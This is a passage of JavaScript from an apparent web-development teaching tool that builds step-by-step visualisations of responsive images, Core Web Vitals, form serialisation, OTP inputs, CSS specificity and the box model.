                    stage: stackHTML(code({ 1: "is-act" }), device, factRow("sizes, part 1", [{ t: "(min-width: 960px)", c: "is-act" }, mobile ? { t: "360 >= 960: no", c: "is-bad" } : { t: "1440 >= 960: yes", c: "is-done" }])),
                    note: mobile
                        ? "<code>sizes</code> is read from left to right. First condition: <code>(min-width: 960px)</code>. The viewport is <code>360px</code>, so it does not match."
                        : "<code>sizes</code> is read from left to right. First condition: <code>(min-width: 960px)</code>. The viewport is <code>1440px</code>, so it matches.",
                },
                {
                    stage: stackHTML(code({ 1: "is-act" }), device, factRow("slot width", [mobile ? { t: "100vw = 360 CSS px", c: "is-done" } : { t: "720 CSS px", c: "is-done" }])),
                    note: mobile
                        ? "No condition matched, so the last value without a condition is used: <code>100vw</code>. The image slot will be <code>360</code> CSS pixels wide."
                        : "The value after the matching condition is used: the image slot will be <code>720</code> CSS pixels wide. The rest of <code>sizes</code> is ignored.",
                },
                {
                    stage: stackHTML(device, factRow("slot width", [{ t: `${slot} CSS px`, c: "is-cmp" }]), factRow("needs", [{ t: `${slot} x 2 = ${needed} pixels wide`, c: "is-act" }])),
                    note: `The slot width is multiplied by the pixel ratio: <code>${slot} × 2 = ${needed}</code>. A sharp picture needs a file that is at least <code>${needed}</code> pixels wide.`,
                },
            ];
            for (let i = 0; i <= Math.min(2, pick + 1); i++) frames.push({ stage: cand(i), note: candNote(i) });
            frames.push(
                {
                    stage: stackHTML(
                        code({ 2: "is-act" }),
                        factRow("reserved box", [{ t: "1600 / 900 = 16:9", c: "is-cmp" }, { t: `${slot} x ${boxH} CSS px`, c: "is-done" }, { t: "layout shift: 0", c: "is-done" }])
                    ),
                    note: `While <code>${files[pick].split(" ")[0]}</code> downloads, <code>width="1600" height="900"</code> gives the ratio 16:9. The browser reserves a box of <code>${slot} × ${boxH}</code>, so nothing moves when the picture arrives.`,
                },
                {
                    stage: stackHTML(
                        factRow("srcset + sizes", [{ t: `${files[pick]}`, c: "is-done" }, { t: "chosen before CSS", c: "is-done" }]),
                        factRow("width + height", [{ t: `box ${slot} x ${boxH} reserved`, c: "is-done" }, { t: "CLS 0.00", c: "is-done" }])
                    ),
                    note: `<b>Conclusion.</b> Slot width from <code>sizes</code> times pixel ratio gives the needed width (<code>${needed}</code>), and the smallest file that reaches it wins. <code>width</code> and <code>height</code> keep the layout still.`,
                }
            );
            return frames;
        },
    };

    VIZ["q04-cls-hero-fix"] = {
        title: "Above-the-Fold Hero LCP & CLS: Unsized Lazy PNG vs Eager <picture>",
        legend: [["lg-out", "layout shift / late image"], ["lg-done", "stable and fast"], ["lg-act", "happening now"], ["lg-cmp", "reserved or waiting"]],
        options: [
            { value: "optimal", label: "Optimal: width/height + fetchpriority='high' AVIF" },
            { value: "baseline", label: "Baseline: Unsized loading='lazy' PNG (0.28 CLS)" },
        ],
        build(opt = "optimal") {
            const phone = (title, boxes) => layoutStageSVG(760, 166, title, boxes);
            if (opt === "baseline") {
                return buildTraceFrames([
                    {
                        stage: stackHTML(
                            codeHTML(["<section class=\"hero\">", "  <img src=\"hero.png\" loading=\"lazy\" alt=\"...\">", "</section>", "<p>Article lead paragraph ...</p>"], { 1: "is-act" }),
                            factRow("hero.png", [{ t: "2.4 MB", c: "is-bad" }, { t: "no width, no height", c: "is-bad" }, { t: "loading=\"lazy\"", c: "is-bad" }])
                        ),
                        note: "The hero image is the largest thing at the top of the page. It is one <code>2.4 MB</code> PNG, has no <code>width</code> and <code>height</code>, and is marked <code>loading=\"lazy\"</code>. The phone is <code>360px</code> wide.",
                    },
                    {
                        stage: factRow("t = 0 ms", [{ t: "HTML arrives", c: "is-cmp" }, { t: "lazy: request is not started", c: "is-bad" }]),
                        note: "<code>t = 0 ms</code>. Normally the browser starts image downloads as soon as it sees the tag. A lazy image is different: it waits until layout shows that the image is near the screen.",
                    },
                    {
                        stage: phone("t = 180 ms: first paint", [
                            { x: 40, y: 34, w: 680, h: 14, label: "<img>: 0px high", state: "n-out" },
                            { x: 40, y: 56, w: 680, h: 48, label: "lead paragraph at y = 56px", state: "n-act" },
                        ]),
                        note: "<code>t = 180 ms</code>. First paint. Without <code>width</code> and <code>height</code> the empty image is <code>0px</code> high, so the paragraph sits at the top, at <code>y = 56px</code>. The user starts to read.",
                    },
                    {
                        stage: stackHTML(
                            factRow("t = 180 ms", [{ t: "layout: image is on screen", c: "is-cmp" }, { t: "request starts now", c: "is-act" }]),
                            factRow("lost", [{ t: "180 ms before the first byte is asked for", c: "is-bad" }])
                        ),
                        note: "Only now does the browser know that the image is on screen, and it sends the request. <code>180 ms</code> were lost before the download even began.",
                    },
                    {
                        stage: phone("t = 2000 ms: still downloading 2.4 MB", [
                            { x: 40, y: 34, w: 680, h: 14, label: "<img>: 0px high", state: "n-out" },
                            { x: 40, y: 56, w: 680, h: 48, label: "the user is reading this paragraph", state: "n-done" },
                        ]),
                        note: "<code>t = 2000 ms</code>. The PNG is still downloading on the mobile network. The page looks finished, and the user is in the middle of a sentence.",
                    },
                    {
                        stage: phone("t = 4100 ms: the image appears and pushes the text down", [
                            { x: 40, y: 32, w: 680, h: 72, label: "hero.png, 360 x 202", state: "n-out" },
                            { x: 40, y: 112, w: 680, h: 38, label: "paragraph jumps to y = 258px", state: "n-out" },
                        ]),
                        note: "<code>t = 4100 ms</code>. The image arrives. At 16:9 it is <code>202px</code> high on this phone, so the paragraph jumps from <code>y = 56px</code> to <code>y = 258px</code> while the user reads it.",
                    },
                    {
                        stage: stackHTML(
                            factRow("LCP", [{ t: "4.1 s", c: "is-bad" }, { t: "good is 2.5 s or less", c: "is-cmp" }]),
                            factRow("CLS", [{ t: "0.28", c: "is-bad" }, { t: "good is 0.10 or less", c: "is-cmp" }])
                        ),
                        note: "The two Core Web Vitals both fail. LCP, the time until the largest element is painted, is <code>4.1 s</code>. CLS, the amount of unexpected movement, is <code>0.28</code>.",
                    },
                    {
                        stage: factRow("causes", [{ t: "lazy on the hero: late start", c: "is-bad" }, { t: "2.4 MB PNG: slow", c: "is-bad" }, { t: "no size: jump of 202px", c: "is-bad" }]),
                        note: "<b>Conclusion.</b> A lazy, unsized, oversized hero image hurts twice: it arrives late (LCP) and it moves the page when it arrives (CLS).",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        codeHTML(["<picture>", "  <source type=\"image/avif\" srcset=\"hero-400.avif 400w, hero-800.avif 800w, ...\"", "          sizes=\"(min-width: 960px) 720px, 100vw\">", "  <img src=\"hero-800.jpg\" width=\"1600\" height=\"900\"", "       fetchpriority=\"high\" alt=\"...\">", "</picture>"], { 3: "is-act", 4: "is-act" }),
                        factRow("changes", [{ t: "AVIF in 3 widths", c: "is-done" }, { t: "width + height", c: "is-done" }, { t: "not lazy, high priority", c: "is-done" }])
                    ),
                    note: "The same hero as a <code>&lt;picture&gt;</code>: AVIF files in three widths, <code>width</code> and <code>height</code> on the <code>&lt;img&gt;</code>, no <code>loading=\"lazy\"</code>, and <code>fetchpriority=\"high\"</code>.",
                },
                {
                    stage: factRow("t = 0 ms", [{ t: "HTML arrives", c: "is-cmp" }, { t: "image request starts at once", c: "is-act" }, { t: "high priority", c: "is-act" }]),
                    note: "<code>t = 0 ms</code>. The image is not lazy, so the browser starts the download as soon as it sees the tag, at the same time as the CSS. <code>fetchpriority=\"high\"</code> moves it to the front of the queue.",
                },
                {
                    stage: stackHTML(
                        factRow("format", [{ t: "AVIF is supported", c: "is-done" }]),
                        factRow("width", [{ t: "slot 360 x 2 = 720", c: "is-cmp" }, { t: "hero-800.avif, 48 KB", c: "is-done" }])
                    ),
                    note: "Which file? The browser supports AVIF, so the first <code>&lt;source&gt;</code> is used. The slot is <code>360px</code> wide and the pixel ratio is 2, so <code>720</code> pixels are needed: <code>hero-800.avif</code>, only <code>48 KB</code>.",
                },
                {
                    stage: phone("t = 140 ms: first layout reserves the box", [
                        { x: 40, y: 32, w: 680, h: 72, label: "empty box, 360 x 202 (16:9)", state: "n-cmp" },
                        { x: 40, y: 112, w: 680, h: 38, label: "lead paragraph at y = 258px", state: "n-act" },
                    ]),
                    note: "<code>t = 140 ms</code>. First layout. From <code>width=\"1600\" height=\"900\"</code> the browser knows the ratio 16:9 and reserves <code>360 × 202</code>. The paragraph starts at its final place, <code>y = 258px</code>.",
                },
                {
                    stage: phone("t = 500 ms: the file is still on its way", [
                        { x: 40, y: 32, w: 680, h: 72, label: "empty box, still reserved", state: "n-cmp" },
                        { x: 40, y: 112, w: 680, h: 38, label: "the user is reading this paragraph", state: "n-done" },
                    ]),
                    note: "<code>t = 500 ms</code>. The file is still downloading. The user already reads the paragraph, below an empty box that keeps the space.",
                },
                {
                    stage: phone("t = 820 ms: the image fills the reserved box", [
                        { x: 40, y: 32, w: 680, h: 72, label: "hero-800.avif painted", state: "n-done" },
                        { x: 40, y: 112, w: 680, h: 38, label: "paragraph moved 0px", state: "n-done" },
                    ]),
                    note: "<code>t = 820 ms</code>. The AVIF arrives and is painted into the reserved box. The paragraph does not move at all.",
                },
                {
                    stage: stackHTML(
                        factRow("LCP", [{ t: "0.82 s", c: "is-done" }, { t: "before: 4.1 s", c: "is-ghost" }]),
                        factRow("CLS", [{ t: "0.00", c: "is-done" }, { t: "before: 0.28", c: "is-ghost" }]),
                        factRow("bytes", [{ t: "48 KB", c: "is-done" }, { t: "before: 2.4 MB", c: "is-ghost" }])
                    ),
                    note: "Both Core Web Vitals are good now: LCP <code>0.82 s</code> instead of <code>4.1 s</code>, CLS <code>0.00</code> instead of <code>0.28</code>, and the phone downloads <code>48 KB</code> instead of <code>2.4 MB</code>.",
                },
                {
                    stage: factRow("rules", [{ t: "hero: eager + fetchpriority=high", c: "is-done" }, { t: "always width + height", c: "is-done" }, { t: "lazy only below the fold", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Start the hero download early, serve a small modern format, and give every image its <code>width</code> and <code>height</code>. Keep <code>loading=\"lazy\"</code> for images further down the page.",
                },
            ]);
        },
    };

    VIZ["t05-form-lifecycle"] = {
        title: "HTML Form Control Serialization into FormData Payload",
        legend: [["lg-done", "serialized in payload"], ["lg-out", "omitted from payload"], ["lg-act", "inspecting control"]],
        build() {
            const controls = [
                { label: "name='email' val='ada@x.io'", ok: true, kv: "email=ada%40x.io", why: "has `name` and is enabled" },
                { label: "id='note' (NO name!)", ok: false, kv: "", why: "missing `name` attribute (id never submits!)" },
                { label: "name='plan' disabled", ok: false, kv: "", why: "`disabled` controls are excluded from FormData" },
                { label: "name='org' readonly", ok: true, kv: "org=Acme", why: "`readonly` controls ARE included in FormData" },
                { label: "checkbox 'tos' checked", ok: true, kv: "tos=yes", why: "checked checkbox serializes its value" },
            ];
            const frames = [];
            const payload = [];
            controls.forEach((c, idx) => {
                if (c.ok) payload.push(c.kv);
                const marks = {};
                for (let j = 0; j < idx; j++) marks[j] = controls[j].ok ? "is-done" : "is-out";
                marks[idx] = "is-active";
                frames.push({
                    stage: stackHTML(
                        cellsHTML(controls.map((x) => x.label), marks),
                        rowHTML("FormData", payload.length ? payload.map((p) => ({ t: p, c: "is-done" })) : [{ t: "(empty)", c: "is-ghost" }])
                    ),
                    note: `Control ${idx + 1}: <code>${esc(c.label)}</code> — ${esc(c.why)}.`,
                });
            });
            frames.push({
                stage: rowHTML("HTTP POST Body", [{ t: "email=ada%40x.io&org=Acme&tos=yes", c: "is-done" }]),
                note: "<b>Conclusion.</b> <code>id</code> links <code>&lt;label for&gt;</code> and ARIA; <code>name</code> drives submission; <code>disabled</code> omits values while <code>readonly</code> submits them.",
            });
            return frames;
        },
    };

    VIZ["q05-otp-form"] = {
        title: "6-Digit OTP Input: type='number' Pitfalls vs inputmode='numeric'",
        legend: [["lg-out", "corrupted / zoom bug"], ["lg-done", "leading zero + SMS autofill intact"], ["lg-act", "user interaction"]],
        options: [
            { value: "optimal", label: "Optimal: type='text' + inputmode='numeric' + 1rem" },
            { value: "number-bug", label: "Baseline: type='number' + 13px Font" },
        ],
        build(opt = "optimal") {
            const bad = opt === "number-bug";
            const code = bad
                ? ['<input type="number"', '  placeholder="Enter code"', '  style="font-size: 13px">', '<button>Verify</button>']
                : ['<label for="otp-code">Verification code</label>', '<input id="otp-code" name="otp" type="text"', '  inputmode="numeric" autocomplete="one-time-code"', '  pattern="[0-9]{6}" maxlength="6" required', '  aria-describedby="otp-hint">  <!-- font-size: 1rem -->', '<fieldset><legend>Billing cycle</legend> radios </fieldset>'];
            const step = (marks, label, items, note) => ({ stage: stackHTML(codeHTML(code, marks), factRow(label, items)), note });
            if (bad) {
                return buildTraceFrames([
                    step({}, "goal", [{ t: "type the SMS code 004819" }, { t: "send otp=004819" }], "A user on a phone has to enter the 6-digit code <code>004819</code>. The form uses <code>type=\"number\"</code>, a placeholder and a <code>13px</code> font."),
                    step({ 2: "is-act" }, "tap", [{ t: "13px < 16px", c: "is-bad" }, { t: "iOS zooms the page", c: "is-bad" }], "The user taps the field. iOS Safari auto-zooms any input with text smaller than <code>16px</code>, and the Submit button can slide off screen."),
                    step({ 1: "is-act" }, "typing", [{ t: "field: 0", c: "is-act" }, { t: "placeholder gone", c: "is-bad" }], "After the first digit <code>0</code> the placeholder disappears. There is no <code>&lt;label&gt;</code>, so nothing on screen says what the field is for."),
                    step({ 0: "is-act" }, "SMS arrives", [{ t: "no autocomplete hint", c: "is-bad" }, { t: "user retypes by hand", c: "is-cmp" }], "The SMS with <code>004819</code> arrives. Without <code>autocomplete=\"one-time-code\"</code> the field does not tell the phone to offer the code, so the user switches apps and copies it."),
                    step({ 0: "is-act" }, "as a number", [{ t: 'text "004819"', c: "is-act" }, { t: "number 4819", c: "is-bad" }], "The browser treats the field as a quantity, not as a string of digits. As a number, <code>004819</code> is <code>4819</code>: the two leading zeros mean nothing."),
                    step({ 0: "is-out" }, "scroll wheel", [{ t: "before: 004819", c: "is-cmp" }, { t: "after: 4820", c: "is-bad" }], "An arrow key, a spinner click or (in some browsers) a scroll wheel over the focused field adds 1. The value becomes <code>4820</code> and the code is wrong."),
                    step({ 0: "is-act" }, "length check", [{ t: "maxlength ignored", c: "is-bad" }, { t: "pattern ignored", c: "is-bad" }], "<code>maxlength</code> and <code>pattern</code> do not work on <code>type=\"number\"</code>. A 4-digit or 9-digit entry is not stopped by the browser."),
                    step({ 0: "is-out", 1: "is-out" }, "submit", [{ t: "no name attribute", c: "is-bad" }, { t: "FormData is empty", c: "is-bad" }], "The input has no <code>name</code>. Pressing Verify sends nothing for this field, so the server receives no code at all."),
                    step({ 0: "is-out", 1: "is-out", 2: "is-out" }, "result", [{ t: "zoom", c: "is-bad" }, { t: "lost context", c: "is-bad" }, { t: "damaged value", c: "is-bad" }, { t: "empty body", c: "is-bad" }], "<b>Conclusion.</b> <code>type=\"number\"</code> is for quantities. For OTP, ZIP or card codes it, a small font, a placeholder instead of a label and a missing <code>name</code> all break the form."),
                ]);
            }
            return buildTraceFrames([
                step({}, "goal", [{ t: "type the SMS code 004819" }, { t: "send otp=004819&cycle=monthly" }], "The same task: a user on a phone enters the code <code>004819</code> and picks a billing cycle."),
                step({ 0: "is-act" }, "label", [{ t: "tap label: input focused", c: "is-done" }, { t: "stays visible", c: "is-done" }], "A real <code>&lt;label for=\"otp-code\"&gt;</code> names the field, stays on screen while typing and focuses the input when clicked."),
                step({ 4: "is-act" }, "screen reader", [{ t: "Verification code", c: "is-act" }, { t: "+ hint: leading zeros count", c: "is-act" }], "<code>aria-describedby=\"otp-hint\"</code> links the hint text, so a screen reader reads the label and then the hint."),
                step({ 2: "is-act" }, "keyboard", [{ t: "keypad 0-9", c: "is-done" }, { t: "no spinner", c: "is-done" }], "<code>inputmode=\"numeric\"</code> only picks the keypad. The type stays <code>text</code>, so the value is a string and nothing can add 1 to it."),
                step({ 4: "is-act" }, "tap", [{ t: "1rem = 16px", c: "is-act" }, { t: "no auto-zoom", c: "is-done" }], "With <code>font-size: 1rem</code> (16px at default settings) iOS Safari does not zoom when the field gets focus."),
                step({ 2: "is-act" }, "SMS arrives", [{ t: "field: 004819", c: "is-done" }, { t: "both zeros kept", c: "is-done" }], "<code>autocomplete=\"one-time-code\"</code> lets the phone offer the code from the SMS. One tap fills <code>004819</code>."),
                step({ 3: "is-act" }, "validation", [{ t: "4819: blocked", c: "is-bad" }, { t: "004819: valid", c: "is-done" }], "<code>pattern=\"[0-9]{6}\"</code> with <code>required</code> blocks a short code such as <code>4819</code> and accepts exactly six digits."),
                step({ 5: "is-act" }, "billing", [{ t: "Billing cycle, Monthly, checked", c: "is-act" }, { t: "whole row clickable", c: "is-done" }], "<code>&lt;fieldset&gt;</code> and <code>&lt;legend&gt;</code> give the radio buttons a group name. Each wrapping label is a target at least <code>44px</code> tall."),
                step({ 1: "is-done" }, "submit", [{ t: "otp=004819", c: "is-done" }, { t: "cycle=monthly", c: "is-done" }], "<b>Conclusion.</b> <code>type=\"text\"</code> + <code>inputmode=\"numeric\"</code> + <code>autocomplete=\"one-time-code\"</code>, a real label, a <code>name</code> and a <code>1rem</code> font keep the code intact from SMS to server."),
            ]);
        },
    };

    /* ======================================================================
       UNIT 2 — BASIC: CASCADE, BOX MODEL & VISUAL FOUNDATIONS (Topics 6–10)
       ====================================================================== */

    VIZ["t06-cascade-specificity"] = {
        title: "Cascade & Lexicographic Specificity Tuple (A, B, C) Resolution",
        legend: [["lg-act", "comparing column"], ["lg-done", "winning rule"], ["lg-out", "eliminated rule"]],
        build() {
            const head = ["Matching rule", "A (IDs)", "B (class/attr)", "C (tags)"];
            const heads = { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head" };
            const rules = [["R1: nav ul li a", "0", "0", "4"], ["R2: .nav .link.active", "0", "3", "0"], ["R3: #top a", "1", "0", "1"]];
            const grid = (rows, marks, facts) => stackHTML(dataGridHTML([head, ...rows], Object.assign({}, heads, marks)), factRow("state", facts));
            return buildTraceFrames([
                { stage: grid(rules.map((r) => [r[0], "?", "?", "?"]), {}, [{ t: "3 rules set color on one <a>" }]), note: "Three normal author rules, no <code>@layer</code>, all target the same <code>&lt;a&gt;</code> and set <code>color</code>. Origin and layer are equal, so specificity decides." },
                { stage: grid(rules, { "1,3": "is-act" }, [{ t: "R1 = (0, 0, 4)", c: "is-act" }]), note: "Count R1 <code>nav ul li a</code>: no IDs, no classes, four tag names. Its tuple is <code>(0, 0, 4)</code>." },
                { stage: grid(rules, { "2,2": "is-act" }, [{ t: "R2 = (0, 3, 0)", c: "is-act" }]), note: "Count R2 <code>.nav .link.active</code>: three classes. The space between them is a combinator and adds nothing: <code>(0, 3, 0)</code>." },
                { stage: grid(rules, { "3,1": "is-act", "3,3": "is-act" }, [{ t: "R3 = (1, 0, 1)", c: "is-act" }]), note: "Count R3 <code>#top a</code>: one ID and one tag: <code>(1, 0, 1)</code>." },
                { stage: grid(rules, { "1,1": "is-cmp", "2,1": "is-cmp", "3,1": "is-done", "3,0": "is-done" }, [{ t: "column A: 1 > 0" }, { t: "R3 wins", c: "is-done" }]), note: "Compare column A first: <code>1 &gt; 0</code>, so R3 wins at once. B and C are never looked at. Even <code>(0, 99, 0)</code> loses to <code>(1, 0, 0)</code>." },
                { stage: grid(rules.slice(0, 2), { "1,2": "is-cmp", "2,2": "is-done", "2,0": "is-done" }, [{ t: "#top a removed", c: "is-ghost" }, { t: "column B: 3 > 0, R2 wins", c: "is-done" }]), note: "Remove R3. Column A ties at <code>0</code>, so compare column B: <code>3 &gt; 0</code>. Three classes beat four tags, and R2 wins." },
                { stage: grid([[":where(#top .nav .link)", "0", "0", "0"], [".link", "0", "1", "0"]], { "1,2": "is-cmp", "2,2": "is-done", "2,0": "is-done" }, [{ t: ":where() counts as zero", c: "is-cmp" }]), note: "<code>:where(#top .nav .link)</code> has specificity <code>(0, 0, 0)</code> whatever it holds, so a single class <code>.link</code> overrides it. Good for resets and defaults." },
                { stage: grid([[".link:hover (line 10)", "0", "2", "0"], [".link:active (line 16)", "0", "2", "0"]], { "1,0": "is-cmp", "2,0": "is-done" }, [{ t: "tuples equal" }, { t: "line 16 is later", c: "is-done" }]), note: "Exact tie: <code>(0, 2, 0)</code> and <code>(0, 2, 0)</code>. Source order decides, so <code>.link:active</code> on line 16 wins while the link is hovered and pressed." },
                { stage: factRow("decision order", [{ t: "1. origin + !important", c: "is-done" }, { t: "2. @layer", c: "is-done" }, { t: "3. (A, B, C)", c: "is-done" }, { t: "4. source order", c: "is-done" }]), note: "<b>Conclusion.</b> The cascade checks origin, then <code>@layer</code>, then specificity column by column, then source order. A later step matters only when the earlier ones tie." },
            ]);
        },
    };

    VIZ["q06-specificity-fix"] = {
        title: "Fixing Specificity Debt: #header Chain + !important vs Flat Classes",
        legend: [["lg-out", "specificity debt"], ["lg-done", "clean (0,1,0) -> (0,2,0)"], ["lg-act", "refactoring"]],
        options: [
            { value: "flat", label: "Optimal: .nav-link (0,1,0) + [aria-current] (0,2,0)" },
            { value: "legacy", label: "Baseline: #header Chain (1,1,4) + !important" },
        ],
        build(opt = "flat") {
            const step = (code, marks, facts, note) => ({ stage: stackHTML(codeHTML(code, marks), factRow("active link", facts)), note });
            if (opt === "legacy") {
                const c1 = ["#header nav ul li a.nav-link { color: #94a3b8 }"];
                const c2 = [...c1, ".is-active { color: #2dd4bf }"];
                const c3 = [c1[0], ".is-active { color: #2dd4bf !important }"];
                const c4 = [...c3, ".nav-link.is-disabled { color: #475569 }"];
                const c5 = [...c3, ".nav-link.is-disabled { color: #475569 !important }"];
                return buildTraceFrames([
                    step(c1, {}, [{ t: 'class="nav-link"' }, { t: "color: grey" }], "A legacy header styles its links through <code>#header</code> and a long chain of tags. All links are grey <code>#94a3b8</code>."),
                    step(c1, { 0: "is-act" }, [{ t: "specificity (1, 1, 4)", c: "is-cmp" }], "Count it: one ID, one class <code>.nav-link</code>, four tags <code>nav ul li a</code>. The base colour already sits at <code>(1, 1, 4)</code>."),
                    step(c2, { 1: "is-act" }, [{ t: 'class="nav-link is-active"' }, { t: "(0, 1, 0)", c: "is-act" }], "To highlight the current page, a developer adds the class <code>is-active</code> and a rule with specificity <code>(0, 1, 0)</code>."),
                    step(c2, { 0: "is-done", 1: "is-out" }, [{ t: "(1,1,4) > (0,1,0)", c: "is-cmp" }, { t: "still grey", c: "is-bad" }], "Column A decides: <code>1 &gt; 0</code>. The new rule loses, and the active link stays grey even though the class is in the HTML."),
                    step(c3, { 1: "is-act" }, [{ t: "teal at last", c: "is-done" }, { t: "uses !important", c: "is-bad" }], "The quick fix is <code>!important</code>. It beats every normal declaration, so the link turns teal."),
                    step(c4, { 2: "is-act" }, [{ t: 'class="nav-link is-active is-disabled"' }], "Later someone wants a disabled look and writes <code>.nav-link.is-disabled</code> at <code>(0, 2, 0)</code>."),
                    step(c4, { 1: "is-done", 2: "is-out" }, [{ t: "disabled link still teal", c: "is-bad" }], "A normal declaration can never beat an <code>!important</code> one, however specific. The disabled colour is ignored."),
                    step(c5, { 2: "is-act" }, [{ t: "2 x !important", c: "is-bad" }], "The only way forward is another <code>!important</code>. Now <code>(0, 2, 0)</code> beats <code>(0, 1, 0)</code> inside the important group, and the cycle goes on."),
                    step(c5, { 0: "is-out", 1: "is-out", 2: "is-out" }, [{ t: "every override escalates", c: "is-bad" }], "<b>Conclusion.</b> One <code>#id</code> in component CSS starts an <code>!important</code> war. Fix the cause, the heavy selector, instead of adding weight on top."),
                ]);
            }
            const a = ["#header nav ul li a.nav-link { color: #94a3b8 }", ".is-active { color: #2dd4bf !important }"];
            const b = [".nav-link { color: #94a3b8 }", a[1]];
            const c = [b[0], '.nav-link[aria-current="page"],', ".nav-link.is-active { color: #2dd4bf }"];
            const d = [...c, ".nav-link.is-disabled { color: #475569 }"];
            return buildTraceFrames([
                step(a, {}, [{ t: "teal" }, { t: "(1,1,4) + !important", c: "is-bad" }], "Start from the legacy code. It looks right, but it only works because of a heavy ID chain and <code>!important</code>."),
                step(b, { 0: "is-act" }, [{ t: "base (0, 1, 0)", c: "is-act" }], "Replace the ID chain with one class. <code>id=\"header\"</code> stays in the HTML for anchors and scripts, but no CSS rule uses it."),
                step(c, { 1: "is-act", 2: "is-act" }, [{ t: "!important removed", c: "is-done" }, { t: "state (0, 2, 0)", c: "is-act" }], "Write the active state as a class plus an attribute or a second class. Each selector weighs <code>(0, 2, 0)</code> and needs no <code>!important</code>."),
                step(c, { 0: "is-cmp", 1: "is-done" }, [{ t: "(0,2,0) > (0,1,0)", c: "is-cmp" }, { t: "teal", c: "is-done" }], "On the current page both rules match. Column B decides, <code>2 &gt; 1</code>, so the active link is teal."),
                step(c, { 0: "is-done", 1: "is-out", 2: "is-out" }, [{ t: "other links grey", c: "is-done" }], "A link without <code>aria-current</code> or <code>is-active</code> matches only the base rule and stays grey."),
                step(c, { 1: "is-done" }, [{ t: 'aria-current="page"', c: "is-done" }, { t: "seen and announced", c: "is-done" }], "Styling from <code>aria-current=\"page\"</code> gives one source of truth: the same attribute colours the link and tells screen readers it is the current page."),
                step(d, { 3: "is-done" }, [{ t: "disabled overrides active", c: "is-done" }], "A new <code>.is-disabled</code> rule is also <code>(0, 2, 0)</code>. It comes later, so source order lets it win with no extra weight."),
                step(d, { 0: "is-done", 2: "is-done", 3: "is-done" }, [{ t: "0 IDs in CSS", c: "is-done" }, { t: "0 !important", c: "is-done" }], "<b>Conclusion.</b> Keep base styles at <code>(0, 1, 0)</code> and states at <code>(0, 2, 0)</code>. Every later override then stays simple."),
            ]);
        },
    };

    VIZ["t07-box-model"] = {
        title: "CSS Box Model: content-box (344px) vs border-box (300px) & Margin Collapse",
        legend: [["lg-act", "content area"], ["lg-cmp", "padding + border"], ["lg-done", "locked 300px border-box"], ["lg-out", "344px overflow"]],
        options: [
            { value: "border-box", label: "box-sizing: border-box (300px Outer Locked)" },
            { value: "content-box", label: "box-sizing: content-box (344px Inflation!)" },
        ],
        build(opt = "border-box") {
            const bb = opt !== "content-box";
            /* pad and border in px; the drawing is 1:1 wide and centred on x = 380 */
            const draw = (label, pad, border, state, text) => {
                const content = bb ? 300 - 2 * (pad + border) : 300;
                const outer = content + 2 * (pad + border);
                const boxes = [{ x: 380 - outer / 2, y: 36, w: outer, h: 76, label: "", state: pad || border ? state : "n-idle" }];
                boxes.push({ x: 380 - content / 2, y: 48, w: content, h: 52, label: text || `content ${content}px`, state: "n-act" });
                return stackHTML(
                    layoutStageSVG(760, 148, label, boxes, [{ x: 230, y: 128, text: "|" }, { x: 530, y: 128, text: "|" }, { x: 380, y: 128, text: "300px parent slot" }]),
                    factRow("width", [{ t: `content ${content}` }, { t: `padding ${2 * pad}` }, { t: `border ${2 * border}` }, { t: `outer ${outer}px`, c: outer > 300 ? "is-bad" : "is-done" }])
                );
            };
            const sizing = bb ? "border-box" : "content-box";
            const layers = factRow("layers", [{ t: "content", c: "is-act" }, { t: "padding", c: "is-cmp" }, { t: "border", c: "is-cmp" }, { t: "margin (outside)" }]);
            const start = [
                { stage: stackHTML(layers, codeHTML([`box-sizing: ${sizing};`, "width: 300px;"])), note: `Every element is a box: content, padding, border, margin. A child inside a <code>300px</code> slot declares <code>width: 300px</code> with <code>box-sizing: ${sizing}</code>.` },
                { stage: draw(`box-sizing: ${sizing}; width: 300px`, 0, 0, "n-cmp"), note: bb ? "With no padding or border, the content is <code>300px</code> wide and fits the slot exactly." : "<code>content-box</code> is the CSS default. <code>300px</code> sets only the content area. With no padding or border yet, it still fits." },
            ];
            if (!bb) {
                return buildTraceFrames([
                    ...start,
                    { stage: draw("padding: 10px", 10, 0, "n-cmp"), note: "Padding goes on the outside of the content. Even <code>padding: 10px</code> makes the box <code>320px</code>, because it is added on both sides." },
                    { stage: draw("padding: 20px", 20, 0, "n-cmp"), note: "Full <code>padding: 20px</code> adds 20 on each side. Content stays <code>300px</code>, the outer width is <code>340px</code>." },
                    { stage: draw("add border: 2px solid", 20, 2, "n-out"), note: "The border is added outside too: <code>300 + 20 + 20 + 2 + 2 = 344px</code>." },
                    { stage: draw("344px box in a 300px slot", 20, 2, "n-out", "content still 300px"), note: "The box is <code>44px</code> wider than its slot, so it overflows and can cause a horizontal scrollbar." },
                    { stage: stackHTML(codeHTML(["input { width: 100%; padding: 12px; }"], { 0: "is-act" }), factRow("in a 300px form", [{ t: "300 + 12 + 12", c: "is-cmp" }, { t: "= 324px + borders", c: "is-bad" }])), note: "The common form bug: <code>width: 100%</code> plus padding. The input is at least <code>24px</code> wider than the form." },
                    { stage: stackHTML(codeHTML(["*, *::before, *::after {", "  box-sizing: border-box;", "}"], { 1: "is-done" }), factRow("same child", [{ t: "outer 300px", c: "is-done" }, { t: "content 256px", c: "is-done" }])), note: "<b>Conclusion.</b> Reset to <code>border-box</code> on every element. Then <code>width</code> means the visible box, and padding and border never push it past <code>300px</code>." },
                ]);
            }
            return buildTraceFrames([
                ...start,
                { stage: draw("padding: 20px", 20, 0, "n-cmp"), note: "Add <code>padding: 20px</code>. It is taken from inside the <code>300px</code>: the content shrinks to <code>260px</code>." },
                { stage: draw("add border: 2px solid", 20, 2, "n-cmp"), note: "Add a <code>2px</code> border. The content shrinks again to <code>256px</code>, and the outer width is still <code>300px</code>." },
                { stage: draw("padding: 40px", 40, 2, "n-cmp"), note: "Even <code>padding: 40px</code> keeps the box at <code>300px</code>. Only the content area gets smaller: <code>216px</code>." },
